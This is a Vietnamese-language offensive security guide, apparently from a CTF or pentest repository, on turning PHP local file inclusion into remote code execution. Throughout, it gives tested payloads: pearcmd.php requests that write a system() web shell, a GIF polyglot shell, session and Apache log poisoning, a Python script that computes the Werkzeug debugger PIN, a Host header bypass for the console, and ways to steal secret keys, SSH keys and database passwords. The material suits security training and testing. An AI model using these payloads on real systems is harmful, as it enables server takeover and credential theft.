# Từ LFI lên RCE

Có LFI trong PHP nghĩa là bạn **chạy được mã PHP nằm trong bất kỳ tệp nào mà server đọc được**. Bài toán còn lại chỉ là: làm sao đưa mã của bạn vào một tệp nào đó trên server, rồi include tệp đó.

![Đưa mã vào một tệp trên server rồi include nó](hinh-anh/lfi-len-rce.svg)

> **Môi trường đã chạy thử:** PHP 8.3.37 với Apache 2.4 (image `php:8.3-apache`, không có `php.ini`), Flask 3.1 với Werkzeug 3.1.8 và 3.1.9 trên Python 3.12. Các ví dụ dùng tham số bị lỗi tên là `page`.

## Mục lục

- [Chọn cách nào?](#chọn-cách-nào)
- [pearcmd.php](#pearcmdphp)
- [Tải tệp lên rồi include](#tải-tệp-lên-rồi-include)
- [Đầu độc session](#đầu-độc-session)
- [Đầu độc log](#đầu-độc-log)
- [Mã PIN của Werkzeug debugger](#mã-pin-của-werkzeug-debugger)
- [Đọc tệp để chiếm quyền theo cách khác](#đọc-tệp-để-chiếm-quyền-theo-cách-khác)
- [Tham khảo](#tham-khảo)

## Chọn cách nào?

| Cách | Cần gì | Ghi chú |
|---|---|---|
| Chuỗi filter | Điều khiển được phần đầu đường dẫn | Không cần gì thêm, nên thử đầu tiên. Xem [Wrapper của PHP](PHP-Wrappers.md#chuỗi-filter-chạy-mã-không-cần-tệp-nào) |
| `data://`, `php://input`, RFI | `allow_url_include=On`, điều khiển được phần đầu đường dẫn | Hiếm gặp, xem [Wrapper của PHP](PHP-Wrappers.md#chạy-mã-khi-allow_url_include-bật) |
| `pearcmd.php` | `register_argc_argv=On` và có cài PEAR | Mặc định đúng với image Docker chính thức của PHP |
| Tải tệp lên rồi include | Có chức năng tải lên, biết tệp nằm ở đâu | Ảnh chứa mã PHP vẫn qua được bước kiểm tra ảnh |
| Đầu độc session | Một giá trị bạn điều khiển được lưu vào session | |
| Đầu độc log | Tiến trình web đọc được tệp log | Hiếm trên server thật, gặp trong bài CTF thiết kế sẵn |
| Mã PIN Werkzeug | Ứng dụng Flask bật debug, đọc được tệp | Không phải PHP, nhưng cũng đi từ đọc tệp lên RCE |

Khi ứng dụng ghép tiền tố (`include("pages/" . $page)`), wrapper và chuỗi filter mất tác dụng. **Các cách còn lại vẫn dùng được**, vì chúng chỉ cần include một tệp có thật bằng `../` (đã thử với `pearcmd.php`).

## pearcmd.php

PEAR là trình quản lý gói cũ của PHP, và tệp dòng lệnh `pearcmd.php` của nó có sẵn trong image Docker chính thức tại `/usr/local/lib/php/pearcmd.php`. Trên Debian, Ubuntu cài gói `php-pear` thì tệp nằm ở `/usr/share/php/pearcmd.php` (chưa thử).

**Vì sao chạy được:** khi `register_argc_argv=On`, PHP tách query string theo dấu `+` thành mảng `$argv`, giống như tham số dòng lệnh. Include `pearcmd.php` thì nó đọc `$argv` và chạy lệnh PEAR tương ứng. Lệnh `config-create` ghi một tệp cấu hình ra vị trí bạn chọn, với nội dung chứa chuỗi bạn đưa vào. Thiết lập này mặc định là On khi không có `php.ini`, đúng với image Docker chính thức. Cả hai tệp mẫu `php.ini-production` và `php.ini-development` đều tắt nó, nên server dùng `php.ini` theo mẫu sẽ không dính cách này.

**Bước 1:** ghi tệp `/tmp/shell.php`. Gửi bằng Burp Repeater hoặc `curl -g` để `<?=` và `?>` đi nguyên văn, **không mã hoá URL**:

```text
GET /index.php?+config-create+/&page=/usr/local/lib/php/pearcmd.php&/<?=system($_GET['c'])?>+/tmp/shell.php HTTP/1.1
```

**Bước 2:** include tệp vừa ghi:

```text
GET /index.php?page=/tmp/shell.php&c=id HTTP/1.1
```

Kết quả thử: chạy được, nhưng lệnh chạy **nhiều lần** (24 lần trong lần thử), vì chuỗi của bạn lặp lại ở mọi mục trong tệp cấu hình. Nên dùng lệnh chỉ đọc như `cat /flag*`.

Dấu `/` ngay sau `config-create+` là để đối số đầu tiên bắt đầu bằng `/`, vì lệnh này đòi một đường dẫn tuyệt đối. Các biến thể đã thử:

| Tình huống | Giá trị của `page` ở bước 1 |
|---|---|
| Không có gì đặc biệt | `/usr/local/lib/php/pearcmd.php` |
| Có tiền tố `pages/` | `../../../../../usr/local/lib/php/pearcmd.php` |
| Tự thêm `.php` | `/usr/local/lib/php/pearcmd` |

## Tải tệp lên rồi include

`include` không quan tâm đuôi tệp: gặp mã PHP ở đâu trong tệp là chạy ở đó. Vậy chỉ cần một ảnh có mã PHP bên trong:

```bash
printf 'GIF89a<?php system($_GET["c"]); ?>' > avatar.gif
```

Tệp này bắt đầu bằng `GIF89a` nên `getimagesize()` và `finfo` đều nhận là `image/gif` (đã thử). Tải lên, rồi:

```text
?page=uploads/avatar.gif&c=id
```

Kết quả thử: trang in `GIF89a` rồi đến kết quả lệnh `id`.

**Tìm tệp vừa tải lên nằm ở đâu:** xem phản hồi của request tải lên, thẻ `<img src=...>` trên trang hồ sơ, hoặc đọc mã nguồn chức năng tải lên bằng `php://filter`. Tên tệp bị đổi ngẫu nhiên thì mã nguồn cho biết quy tắc đặt tên.

Muốn qua các bước kiểm tra phức tạp hơn (đuôi tệp, Content-Type, ảnh PNG thật), xem [File Upload](../File-Upload/README.md). Còn cách dùng tệp nén zip với `phar://` thì ở [Wrapper của PHP](PHP-Wrappers.md#tệp-nén-với-phar-và-zip).

## Đầu độc session

PHP lưu dữ liệu session vào tệp `sess_<PHPSESSID>` trong thư mục `session.save_path`. Nếu ứng dụng lưu vào session một giá trị bạn điều khiển được (tên đăng nhập, ngôn ngữ, giao diện), hãy đặt giá trị đó là mã PHP.

1. Đặt giá trị thành `<?php system($_GET['c']); ?>`, ví dụ đăng ký tài khoản với tên như vậy.
2. Lấy `PHPSESSID` trong cookie của bạn.
3. Include tệp session:

```text
?page=/tmp/sess_PHPSESSID_CỦA_BẠN&c=id
```

Tệp session trông như sau, phần mã nằm trong chuỗi nhưng `include` vẫn chạy nó:

```text
name|s:28:"<?php system($_GET['c']); ?>";
```

| Môi trường | Thư mục session |
|---|---|
| Image Docker chính thức (`session.save_path` để trống) | `/tmp/` (đã thử) |
| Debian, Ubuntu cài PHP bằng `apt` | `/var/lib/php/sessions/` (chưa thử) |

Nếu ứng dụng mã hoá HTML giá trị trước khi lưu (`<` thành `&lt;`), mã sẽ không chạy. Hãy tìm một giá trị khác được lưu nguyên văn.

## Đầu độc log

Apache ghi mỗi request vào `access.log`, kể cả header `User-Agent`. Gửi một request có `User-Agent` là mã PHP, rồi include tệp log:

```bash
curl -s -A "<?php system(\$_GET['c']); ?>" http://TARGET/
```

```text
?page=/var/log/apache2/access.log&c=id
```

Kết quả thử cho thấy ba điều phải nhớ:

- **Chỉ dùng dấu nháy đơn trong payload.** Apache ghi dấu `"` thành `\"`, khiến mã PHP sai cú pháp.
- **Một payload sai là hỏng luôn tệp log.** Khi include, PHP gặp lỗi cú pháp ở dòng đó và dừng, các payload đúng gửi sau cũng không cứu được. Hãy thử payload ở máy mình trước, gửi một lần cho đúng.
- **Đặt payload trong header, đừng đặt trong URL.** Đường dẫn và query string được ghi nguyên dạng mã hoá (`%27` vẫn là `%27`), nên mã không chạy.

Điều kiện để cách này dùng được: tiến trình web phải đọc được tệp log. Trên Debian, Ubuntu cài Apache bằng `apt`, tệp log thuộc `root:adm` với quyền `0640` nên `www-data` không đọc được. Trong image Docker chính thức, `access.log` chỉ là liên kết tới `/dev/stdout`. Vì vậy cách này chủ yếu gặp trong bài CTF được thiết kế cho nó.

| Web server | Tệp log hay gặp |
|---|---|
| Apache (Debian, Ubuntu) | `/var/log/apache2/access.log`, `/var/log/apache2/error.log` |
| Apache (CentOS, RHEL) | `/var/log/httpd/access_log`, `/var/log/httpd/error_log` |
| Nginx | `/var/log/nginx/access.log`, `/var/log/nginx/error.log` |

Repo này không đưa vào các kỹ thuật cần gửi dồn dập request để thắng một cuộc đua thời gian (tệp tạm khi upload, tiến độ upload của session), vì chúng tạo tải rất lớn cho server.

## Mã PIN của Werkzeug debugger

Không phải PHP, nhưng cùng tinh thần "đọc tệp lên RCE" và rất hay gặp trong CTF.

**Dấu hiệu:** ứng dụng Flask chạy với `debug=True`. Gây lỗi bất kỳ (sai kiểu dữ liệu, thiếu tham số) là thấy trang traceback có chữ "Werkzeug Debugger". Đường dẫn `/console` mở ra một ô nhập mã PIN. Có đúng PIN là chạy được Python trên server.

**Ý tưởng:** PIN không ngẫu nhiên mà được tính từ thông tin của máy. Có lỗi đọc tệp thì đọc các thông tin đó và tự tính ra PIN.

| Giá trị | Lấy ở đâu |
|---|---|
| User chạy ứng dụng | Biến `USER` hoặc `LOGNAME` trong `/proc/self/environ`. Không có thì lấy `Uid:` trong `/proc/self/status` rồi tra `/etc/passwd` |
| `flask.app` và `Flask` | Giữ nguyên với ứng dụng Flask thông thường |
| Đường dẫn tệp `flask/app.py` | Có ngay trên trang traceback. Hoặc đoán theo phiên bản Python, ví dụ `/usr/local/lib/python3.12/site-packages/flask/app.py` |
| Địa chỉ MAC | `/sys/class/net/eth0/address`. Card mạng tên khác thì xem danh sách trong `/proc/net/dev` |
| Machine id | `/etc/machine-id`. Không có hoặc rỗng thì `/proc/sys/kernel/random/boot_id` |
| Dòng cgroup | Dòng đầu tiên của `/proc/self/cgroup`, thường là `0::/` |

**Phiên bản quan trọng.** Header `Server: Werkzeug/3.1.8 Python/3.12...` cho biết phiên bản. Đọc mã nguồn từng bản cho thấy:

- Trước 2.0: dùng MD5.
- Từ 2.0 đến 3.1.8: dùng SHA1, chỉ lấy phần sau dấu `/` cuối cùng của dòng cgroup (với `0::/` thì là chuỗi rỗng).
- 3.1.9 (bản mới nhất lúc viết): lấy **nguyên dòng** cgroup.

Script dưới đây in cả ba biến thể. Đã chạy thử với Werkzeug 3.1.8 và 3.1.9: PIN in ra khớp với PIN thật trong log của server.

```python
import hashlib

# Điền các giá trị đọc được qua lỗi đọc tệp
user = "root"                                                    # user chạy ứng dụng
flask_app_py = "/usr/local/lib/python3.12/site-packages/flask/app.py"
mac = "02:42:ac:11:00:02"                                        # /sys/class/net/eth0/address
machine_id = "MACHINE_ID"                                        # /etc/machine-id, không có thì /proc/sys/kernel/random/boot_id
cgroup = "0::/"                                                  # dòng đầu tiên của /proc/self/cgroup


def tinh_pin(phan_cgroup, thuat_toan=hashlib.sha1):
    bits = [user, "flask.app", "Flask", flask_app_py,
            str(int(mac.strip().replace(":", ""), 16)), machine_id.strip() + phan_cgroup]
    h = thuat_toan()
    for bit in bits:
        if bit:
            h.update(bit.encode())
    h.update(b"cookiesalt")
    h.update(b"pinsalt")
    so = ("%09d" % int(h.hexdigest(), 16))[:9]
    for nhom in 5, 4, 3:
        if len(so) % nhom == 0:
            return "-".join(so[i:i + nhom].rjust(nhom, "0") for i in range(0, len(so), nhom))


cg = cgroup.strip()
print("Werkzeug 3.1.9 trở lên :", tinh_pin(cg))
print("Werkzeug 2.0 đến 3.1.8 :", tinh_pin(cg.rpartition("/")[2]))
print("Werkzeug trước 2.0     :", tinh_pin(cg.rpartition("/")[2], hashlib.md5))
```

**Dùng PIN:** mở `/console`, nhập PIN, rồi gõ:

```python
__import__('os').popen('cat /flag*').read()
```

**Hai cái bẫy:**

- **Chỉ có 10 lần nhập sai.** Sai đủ 10 lần là console bị khoá cho đến khi server khởi động lại. Hãy thử biến thể khớp với phiên bản trước, đừng đoán bừa.
- **`/console` trả về `400 Bad Request`.** Từ Werkzeug 3.0.3, console chỉ chấp nhận header `Host` là `localhost` hoặc `127.0.0.1`. Header này do bạn gửi, nên chỉ cần sửa thành `Host: 127.0.0.1` cho mọi request tới console (dùng tính năng Match and Replace của Burp cho tiện). Đã thử: `Host: example.com` bị 400, `Host: 127.0.0.1` thì vào được.

## Đọc tệp để chiếm quyền theo cách khác

Không phải lúc nào cũng cần RCE. Đọc được tệp là đủ để lấy những thứ sau:

- **`SECRET_KEY` của Flask** (trong `/proc/self/environ`, `config.py`, `.env`): ký cookie session mới với quyền admin bằng `flask-unsign`, xem [JWT: Cookie có chữ ký nhưng không phải JWT](../JWT/README.md#cookie-có-chữ-ký-nhưng-không-phải-jwt).
- **Khoá bí mật ký JWT** (trong `.env`, `config.js`): tự ký token mới, xem [JWT](../JWT/README.md).
- **Khoá SSH** (`/home/USER/.ssh/id_rsa`): đăng nhập thẳng nếu server mở cổng SSH.
- **Mật khẩu cơ sở dữ liệu** trong tệp cấu hình: dùng được nếu cổng cơ sở dữ liệu mở ra ngoài, hoặc kết hợp với [SSRF](../SSRF/README.md).

## Tham khảo

- [PayloadsAllTheThings: LFI to RCE](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/LFI-to-RCE.md)
- [HackTricks: File Inclusion](https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
- [HackTricks: Werkzeug](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/werkzeug.html)
- [Mã nguồn tính PIN trong Werkzeug](https://github.com/pallets/werkzeug/blob/main/src/werkzeug/debug/__init__.py)
